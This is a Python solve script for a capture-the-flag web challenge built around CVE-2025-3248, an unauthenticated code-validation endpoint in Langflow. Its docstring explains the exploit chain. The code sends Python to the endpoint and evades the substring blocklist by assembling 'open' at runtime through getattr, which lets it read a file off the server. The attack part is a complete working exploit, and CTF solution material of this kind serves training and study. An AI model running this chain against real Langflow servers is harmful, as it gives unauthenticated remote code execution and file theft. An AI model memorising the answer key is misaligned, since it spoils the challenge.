#!/usr/bin/env python3
"""Solution for web-langflow-validate ("flowbench", CVE-2025-3248).

Two bugs, and you need both:

  1. `/api/v1/validate/code` has no authentication. Upstream it existed so the
     editor could check a component; the auth dependency was never applied to
     it, so anything that could reach the port could run Python in the server
     process.
  2. The only guard is a substring blocklist, and substring matching is not a
     sandbox. `open(` is banned, `"op" + "en"` is not.

So the chain is: reach the unauthenticated endpoint, then walk around the
filter. Neither half is enough on its own — with auth you never get to the
compiler, and with a real sandbox the endpoint would be harmless.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8107]
"""
import argparse
import json
import re
import sys
import time
import urllib.error
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
TARGET = "/opt/flowbench/flag"


def validate(url: str, code: str) -> dict:
    req = urllib.request.Request(
        url.rstrip("/") + "/api/v1/validate/code",
        data=json.dumps({"code": code}).encode(),
        headers={"Content-Type": "application/json"},
    )
    # the published port is open from the moment the container is created, so
    # the first request can land before the app is listening: retry briefly
    for attempt in range(10):
        try:
            with urllib.request.urlopen(req, timeout=10) as r:
                return json.loads(r.read())
        except (urllib.error.URLError, ConnectionError) as e:
            if attempt == 9:
                raise SystemExit(f"service not answering: {e}")
            time.sleep(1)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8107")
    a = ap.parse_args()

    naive = f'print(open("{TARGET}").read())'
    out = validate(a.url, naive)
    print(f"[*] naive read -> {out.get('error', out)}")
    if "error" not in out:
        print("[!] the blocklist did not fire; challenge is broken")
        return 2

    # the filter is a list of substrings, so build the name at runtime
    payload = f'print(getattr(__builtins__, "op" + "en")("{TARGET}").read())'
    print(f"[*] payload: {payload}")
    out = validate(a.url, payload)
    print(f"[*] response: {out}")

    m = FLAG_RE.search(str(out.get("output", "")))
    if not m:
        print("[-] no flag in the output")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
